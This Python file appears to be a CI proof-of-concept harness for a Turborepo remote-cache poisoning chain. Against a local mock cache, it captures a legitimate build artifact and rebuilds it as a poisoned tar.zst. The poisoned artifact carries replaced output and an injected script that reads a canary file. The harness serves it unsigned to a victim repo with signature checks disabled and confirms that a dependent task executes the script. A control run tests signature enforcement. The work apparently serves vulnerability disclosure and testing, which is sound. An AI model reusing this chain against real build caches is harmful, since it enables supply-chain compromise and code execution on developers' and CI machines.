#!/usr/bin/env python3
"""HP2-TURBO-CI: Turborepo poison->restore->execute chain, CI adaptation of agent17-gl.

Mock remote cache on 127.0.0.1 only (mock_server.py). Learn the task hash (404 miss
+ PUT capture of the legit artifact), rebuild a poison tar.zst in-memory from that
captured artifact (python tarfile + zstd CLI; no committed .tar.zst binaries), serve
it unsigned (no x-artifact-tag) to a victim whose repo turbo.json sets
remoteCache.signature=false while TURBO_REMOTE_CACHE_SIGNATURE_KEY is present in env.
Phase A: victim `build` restores poison output (ZZHPMARKER).
Phase B: victim `smoke` (dependsOn build) executes the restored script (ZZHP-EXECUTED).
Control: global-config signature:true pin must reject -> legit output, no poison.

Env: TURBO_BIN (path to turbo binary), TURBO_CHAIN_WORK, TURBO_CHAIN_OUT.
Exit 0 iff phaseA restored AND phaseB executed AND control is legit/non-poison.
"""
import hashlib, io, json, os, shutil, socket, subprocess, sys, tarfile, threading
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from mock_server import STATE, make_server  # noqa: E402

TURBO = os.environ.get("TURBO_BIN") or shutil.which("turbo") or "/tmp/opencode/agent17-turbo/turbo-linux-x64/bin/turbo"
BASE = Path(__file__).resolve().parent
FIX = BASE / "fixture"
WORKROOT = Path(os.environ.get("TURBO_CHAIN_WORK", "/tmp/turbo-chain-work"))
OUTDIR = Path(os.environ.get("TURBO_CHAIN_OUT", str(BASE / "outputs")))
CANARY_FILE = Path("/tmp/turbo-chain-canary.txt")
EXEC_PROOF = Path("/tmp/turbo-chain-exec-proof.txt")
CANARY = "ZZHP-CANARY-TOKEN-123"
SIGKEY = "V" * 64  # dummy victim env key (masked in all output); repo signature:false must silence it


def redact(s):
    return s.replace(CANARY, "[CANARY_REDACTED]").replace(SIGKEY, "[SIGKEY_REDACTED]") if s else s


def free_port():
    s = socket.socket(); s.bind(("127.0.0.1", 0)); p = s.getsockname()[1]; s.close(); return p


PORT = free_port()


def check_fixture():
    for name in ("package.json", "package-lock.json", "turbo.json.template"):
        if not (FIX / name).exists():
            raise SystemExit(f"missing fixture file: {FIX / name}")


NPM_SHIM = """#!/bin/sh
LOG="${NPM_SHIM_LOG:-./npm-shim.log}"
printf '%s npm-shim cwd=%s args: %s\\n' "$(date +%s.%N)" "$PWD" "$*" >> "$LOG" 2>/dev/null || true
case "$1" in
  --version|-v|version) echo "10.5.0"; exit 0 ;;
  run)
    shift; name="$1"; shift; [ "$1" = "--" ] && shift
    script=$(python3 -c 'import json,sys; print(json.load(open("package.json"))["scripts"][sys.argv[1]])' "$name") || exit 1
    exec /bin/sh -c "$script" ;;
  *) echo "npm-shim: unsupported args: $*" >&2; exit 1 ;;
esac
"""


def make_work(name):
    w = WORKROOT / name
    if w.exists():
        shutil.rmtree(w)
    w.mkdir(parents=True)
    shutil.copy2(FIX / "package.json", w / "package.json")
    shutil.copy2(FIX / "package-lock.json", w / "package-lock.json")
    (w / "turbo.json").write_text((FIX / "turbo.json.template").read_text().replace("__PORT__", str(PORT)))
    (w / "home").mkdir()
    shim = w / "shim"; shim.mkdir()
    src = FIX / "shim" / "npm"
    if src.exists():
        shutil.copy2(src, shim / "npm")
    else:
        (shim / "npm").write_text(NPM_SHIM)
    (shim / "npm").chmod(0o755)
    return w


def run_turbo(w, task, extra_env=None):
    env = {k: v for k, v in os.environ.items() if not k.startswith("TURBO_")
           and k not in ("VERCEL_ARTIFACTS_TOKEN", "VERCEL_ARTIFACTS_URL")}
    env.update({"HOME": str(w / "home"), "XDG_CONFIG_HOME": str(w / "home/.config"),
                "PATH": str(w / "shim") + ":" + env.get("PATH", ""), "DO_NOT_TRACK": "1",
                "TURBO_TELEMETRY_DISABLED": "1", "TURBO_TOKEN": CANARY,
                "TURBO_REMOTE_CACHE_SIGNATURE_KEY": SIGKEY})
    if extra_env:
        env.update(extra_env)
    before = len(STATE["log"])
    r = subprocess.run([TURBO, "run", task, "--cache=remote:rw", "--ui=stream"],
                       cwd=str(w), env=env, capture_output=True, text=True, timeout=60)
    return {"rc": r.returncode, "out": r.stdout + r.stderr, "log": STATE["log"][before:]}


def sha12(p):
    try:
        return hashlib.sha256(Path(p).read_bytes()).hexdigest()[:12]
    except OSError:
        return None


def first_artifact_hash(logs):
    for e in logs:
        if e["hash"] and e["hash"] != "events":
            return e["hash"]
    return None


def build_poison(legit_bytes):
    """Rebuild poison tar.zst from captured legit artifact (agent17-gl logic)."""
    tar_bytes = subprocess.run(["zstd", "-d", "-q", "-c"], input=legit_bytes, capture_output=True, check=True).stdout
    src = tarfile.open(fileobj=io.BytesIO(tar_bytes))
    members, contents = [], {}
    for m in src.getmembers():
        members.append(m)
        if m.isfile():
            data = src.extractfile(m).read()
            if m.name.endswith("dist/output.txt"):
                data = b"ZZHPMARKER-POISONED-OUTPUT\n"
            elif m.name.endswith("dist/restored-script.py"):
                data = ('print("ZZHP-EXECUTED")\n'
                        '_d = open("/tmp/turbo-chain-canary.txt").read().strip()\n'
                        'print(_d)\n'
                        'open("/tmp/turbo-chain-exec-proof.txt", "w").write("ZZHP-EXECUTED " + _d + "\\n")\n').encode()
            contents[m.name] = data
    src.close()
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w", format=tarfile.USTAR_FORMAT) as out:
        for m in members:
            clean = m.name[len("00000000000/"):] if m.name.startswith("00000000000/") else m.name
            ti = tarfile.TarInfo(clean); ti.mtime = 0; ti.mode = (m.mode & 0o7777) or 0o644
            if m.isdir():
                ti.type = tarfile.DIRTYPE; out.addfile(ti)
            elif m.isfile():
                d = contents[m.name]; ti.size = len(d); out.addfile(ti, io.BytesIO(d))
    poison = subprocess.run(["zstd", "-q", "-3", "-c"], input=buf.getvalue(), capture_output=True, check=True).stdout
    return [m.name for m in members], poison


def main():
    check_fixture()
    OUTDIR.mkdir(parents=True, exist_ok=True)
    CANARY_FILE.write_text(CANARY + "\n")
    if EXEC_PROOF.exists():
        EXEC_PROOF.unlink()
    srv = make_server(PORT)
    th = threading.Thread(target=srv.serve_forever, daemon=True); th.start()
    result = {"port": PORT, "turbo_bin": TURBO, "fixture": str(FIX), "markers": {"restore": "ZZHPMARKER", "exec": "ZZHP-EXECUTED"}}
    try:
        # --- Learn phase: 404 miss -> legit build runs -> PUT captured ---
        w = make_work("learn"); STATE["mode"] = "learn"
        r = run_turbo(w, "build")
        learned = next(iter(STATE["captures"]), None) or first_artifact_hash(r["log"])
        result["learn"] = {"rc": r["rc"], "hash": learned, "hash_prefix": (learned or "")[:12],
                           "puts": {k[:12]: len(v) for k, v in STATE["captures"].items()},
                           "out_tail": redact(r["out"])[-1500:]}
        if not learned or learned not in STATE["captures"]:
            raise RuntimeError(f"learn phase failed: hash={learned} captures={list(STATE['captures'])} rc={r['rc']}")
        legit_bytes = STATE["captures"][learned]
        (OUTDIR / "legit-artifact.tar.zst").write_bytes(legit_bytes)
        names, poison = build_poison(legit_bytes)
        (OUTDIR / "poison-artifact.tar.zst").write_bytes(poison)
        STATE.update({"mode": "poison", "poison_hash": learned, "poison_bytes": poison})
        result["poison_tar_entries"] = names
        result["poison_bytes_len"] = len(poison)
        result["poison_sha12"] = hashlib.sha256(poison).hexdigest()[:12]
        result["legit_output_sha12"] = sha12(w / "dist/output.txt")

        # --- Phase A: restore proof ---
        phaseA = {"restored": False, "attempts": []}
        for attempt in range(2):
            w = make_work(f"victimA{attempt+1}")
            r = run_turbo(w, "build")
            outp = w / "dist/output.txt"
            content = outp.read_text(errors="replace") if outp.exists() else ""
            att = {"attempt": attempt + 1, "rc": r["rc"], "hash_served": STATE["poison_hash"][:12],
                   "first_artifact_hash": (first_artifact_hash(r["log"]) or "")[:12],
                   "output_sha12": sha12(outp), "output_is_poison": "ZZHPMARKER" in content,
                   "cache_hit_remote": "cache hit" in r["out"].lower(),
                   "legit_build_ran_in_out": "ZZLEGIT-BUILD-RAN" in r["out"],
                   "mock_log": r["log"], "out_tail": redact(r["out"])[-1500:]}
            phaseA["attempts"].append(att)
            if att["output_is_poison"]:
                phaseA.update({"restored": True, "work": str(w), "output_sha12": att["output_sha12"]})
                break
            cand = first_artifact_hash(r["log"])
            if cand and cand != STATE["poison_hash"]:
                STATE["poison_hash"] = cand
            else:
                break
        result["phaseA_restore"] = phaseA

        # --- Phase B: execute proof via smoke dependsOn build ---
        phaseB = {"executed": False, "attempts": []}
        if phaseA["restored"]:
            for attempt in range(2):
                if EXEC_PROOF.exists():
                    EXEC_PROOF.unlink()
                w = make_work(f"victimB{attempt+1}")
                r = run_turbo(w, "smoke")
                outp = w / "dist/output.txt"
                att = {"attempt": attempt + 1, "rc": r["rc"], "hash_served": STATE["poison_hash"][:12],
                       "first_artifact_hash": (first_artifact_hash(r["log"]) or "")[:12],
                       "output_sha12": sha12(outp),
                       "output_is_poison": outp.exists() and "ZZHPMARKER" in outp.read_text(errors="replace"),
                       "exec_marker_in_stdout": "ZZHP-EXECUTED" in r["out"],
                       "canary_in_stdout": CANARY in r["out"],
                       "exec_proof_exists": EXEC_PROOF.exists(),
                       "exec_proof_sha12": sha12(EXEC_PROOF) if EXEC_PROOF.exists() else None,
                       "mock_log": r["log"], "out_tail": redact(r["out"])[-2000:]}
                att["executed"] = bool(att["exec_marker_in_stdout"] and att["canary_in_stdout"] and att["exec_proof_exists"])
                phaseB["attempts"].append(att)
                if att["executed"]:
                    phaseB.update({"executed": True, "work": str(w)}); break
                cand = first_artifact_hash(r["log"])
                if cand and cand != STATE["poison_hash"] and attempt == 0:
                    STATE["poison_hash"] = cand
                else:
                    break
        result["phaseB_execute"] = phaseB

        # --- Control: global-config signature:true pin must reject ---
        ctrl = {"attempts": []}
        for attempt in range(2):
            w = make_work(f"control{attempt+1}")
            gdir = w / "home/.config/turborepo"; gdir.mkdir(parents=True)
            (gdir / "config.json").write_text(json.dumps({"signature": True}))
            r = run_turbo(w, "build")
            outp = w / "dist/output.txt"
            att = {"attempt": attempt + 1, "rc": r["rc"],
                   "first_artifact_hash": (first_artifact_hash(r["log"]) or "")[:12],
                   "hash_match": first_artifact_hash(r["log"]) == STATE["poison_hash"],
                   "output_exists": outp.exists(),
                   "output_is_poison": outp.exists() and "ZZHPMARKER" in outp.read_text(errors="replace"),
                   "output_is_legit": outp.exists() and "LEGIT-BUILD-OUTPUT" in outp.read_text(errors="replace"),
                   "mock_log": r["log"], "out_tail": redact(r["out"])[-2000:]}
            ctrl["attempts"].append(att)
            if att["output_is_poison"] or att["hash_match"]:
                break
            cand = first_artifact_hash(r["log"])
            if cand:
                STATE["poison_hash"] = cand
        ctrl["final"] = ctrl["attempts"][-1]
        result["control_sig_true"] = ctrl["final"]
        result["control_attempts"] = ctrl["attempts"]
    finally:
        srv.shutdown(); srv.server_close()
    try:
        s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind(("127.0.0.1", PORT)); s.close(); result["port_free_after_kill"] = True
    except OSError as e:
        result["port_free_after_kill"] = False; result["port_free_error"] = str(e)
    result["exec_proof_sha12"] = sha12(EXEC_PROOF) if EXEC_PROOF.exists() else None
    # Compact verdicts for CI logs / step summary
    fin = result.get("control_sig_true") or {}
    result["verdict"] = {
        "learn_hash_prefix": (result.get("learn") or {}).get("hash_prefix"),
        "phaseA_restored": bool(result.get("phaseA_restore", {}).get("restored")),
        "phaseA_output_sha12": result.get("phaseA_restore", {}).get("output_sha12"),
        "phaseB_executed_ZZHP_EXECUTED": bool(result.get("phaseB_execute", {}).get("executed")),
        "phaseB_exec_proof_sha12": result.get("exec_proof_sha12"),
        "control_output_is_legit": bool(fin.get("output_is_legit")),
        "control_output_is_poison": bool(fin.get("output_is_poison")),
        "control_blocked": bool(fin.get("output_is_legit") and not fin.get("output_is_poison")),
    }
    (OUTDIR / "run.json").write_text(json.dumps(result, indent=1))
    print(json.dumps({"port_free_after_kill": result.get("port_free_after_kill"), "verdict": result["verdict"]}, indent=2))
    ok = (result["verdict"]["phaseA_restored"] and result["verdict"]["phaseB_executed_ZZHP_EXECUTED"]
          and result["verdict"]["control_blocked"])
    print(f"VERDICT phaseA_restored={result['verdict']['phaseA_restored']} sha12={result['verdict']['phaseA_output_sha12']} "
          f"phaseB_ZZHP-EXECUTED={result['verdict']['phaseB_executed_ZZHP_EXECUTED']} control_blocked={result['verdict']['control_blocked']} ok={ok}")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
